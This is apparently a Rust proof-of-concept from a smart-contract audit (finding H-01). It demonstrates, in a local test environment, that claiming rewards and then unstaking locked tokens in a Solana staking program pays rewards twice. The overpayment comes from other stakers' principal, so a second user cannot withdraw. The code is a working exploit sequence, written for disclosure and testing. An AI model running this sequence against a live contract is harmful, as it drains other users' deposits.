//! H-01: `claim_rewards` + `unstake_locked` pay the same rewards twice.
//!
//! `claim_rewards` records what it paid in `user_stake.reward_debt`, but
//! `unstake_locked` recomputes rewards from `stake_timestamp` and never subtracts
//! `reward_debt`. The extra payout comes out of `stake_vault`, i.e. out of other
//! users' principal.
//!
//! Only locked staking is used here, so the M-01 stack overflow in
//! `StakeLiquid` / `UnstakeLiquid` does not affect this PoC.
//! Run: `cargo run --bin locked_double_reward`

use poc::{
    claim_rewards, custom_error, expect_ok, fetch_config, fetch_user_stake, initialize_protocol_config,
    program_so_path, setup, stake_locked, stake_vault_pda, token_balance, unstake_locked, warp_seconds,
    DEFAULT_LIQUID_RATE_BPS, DEFAULT_LOCKED_RATE_BPS, ONE_TOKEN,
};
use solana_sdk::signer::Signer;

const YEAR: i64 = 365 * 24 * 60 * 60;
/// StakeFlowError::InsufficientVaultBalance
const INSUFFICIENT_VAULT_BALANCE: u32 = 6015;

fn main() {
    let mut env = setup();
    println!("program: {}", program_so_path());
    // Default rates: locked 10% APR.
    expect_ok(
        initialize_protocol_config(&mut env, DEFAULT_LIQUID_RATE_BPS, DEFAULT_LOCKED_RATE_BPS),
        "initialize",
    );

    let stake = 1_000 * ONE_TOKEN;
    let (alice, alice_ata) = env.create_user(stake);
    let (bob, bob_ata) = env.create_user(stake);

    expect_ok(stake_locked(&mut env, &alice, stake), "alice stake_locked");
    expect_ok(stake_locked(&mut env, &bob, stake), "bob stake_locked");
    print_state(&env, "alice and bob each stake_locked 1000");

    warp_seconds(&mut env.svm, YEAR);
    // 1000 * 10% * 1 year
    let fair_rewards = 100 * ONE_TOKEN;

    expect_ok(claim_rewards(&mut env, &bob), "bob claim_rewards");
    println!("bob reward_debt       : {}", fmt(fetch_user_stake(&env.svm, &bob.pubkey()).reward_debt));
    print_state(&env, "1 year later: bob claim_rewards");

    expect_ok(unstake_locked(&mut env, &bob), "bob unstake_locked");
    print_state(&env, "bob unstake_locked (rewards paid again)");

    let bob_got = token_balance(&env.svm, &bob_ata);
    println!("bob received          : {}", fmt(bob_got));
    println!("bob fair payout       : {}", fmt(stake + fair_rewards));
    println!("bob overpaid          : {}", fmt(bob_got - stake - fair_rewards));
    assert_eq!(bob_got, stake + 2 * fair_rewards, "bob is paid the rewards twice");

    let res = unstake_locked(&mut env, &alice);
    let code = custom_error(&res);
    println!("\nalice unstake_locked  : {}", match &res {
        Ok(_) => "ok".to_string(),
        Err(_) => format!("FAILED, custom error {code:?} (InsufficientVaultBalance = {INSUFFICIENT_VAULT_BALANCE})"),
    });
    assert_eq!(code, Some(INSUFFICIENT_VAULT_BALANCE), "alice cannot withdraw");
    println!("alice token X ATA     : {}", fmt(token_balance(&env.svm, &alice_ata)));
    println!(
        "alice is owed {} but the vault holds {}",
        fmt(stake + fair_rewards),
        fmt(token_balance(&env.svm, &stake_vault_pda()))
    );
}

fn print_state(env: &poc::Env, label: &str) {
    let cfg = fetch_config(&env.svm);
    println!("--- {label}");
    println!("stake_vault balance   : {}", fmt(token_balance(&env.svm, &stake_vault_pda())));
    println!("config.total_locked   : {}", fmt(cfg.total_locked));
    println!("rewards_distributed   : {}", fmt(cfg.total_rewards_distributed));
}

fn fmt(amount: u64) -> String {
    format!("{}.{:06} ({amount})", amount / ONE_TOKEN, amount % ONE_TOKEN)
}
